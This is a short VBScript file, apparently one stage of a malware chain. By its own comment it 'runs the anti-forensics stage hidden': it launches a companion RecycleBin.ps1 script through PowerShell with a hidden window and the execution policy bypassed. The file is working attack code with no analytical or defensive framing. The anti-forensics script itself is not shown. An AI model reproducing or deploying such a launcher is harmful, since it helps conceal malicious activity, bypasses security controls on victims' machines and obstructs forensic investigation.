' Temp.vbs - runs the anti-forensics stage hidden
Set sh = CreateObject("WScript.Shell")
base = CreateObject("Scripting.FileSystemObject").GetParentFolderName(WScript.ScriptFullName)
sh.Run "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File """ & base & "\RecycleBin.ps1""", 0, False
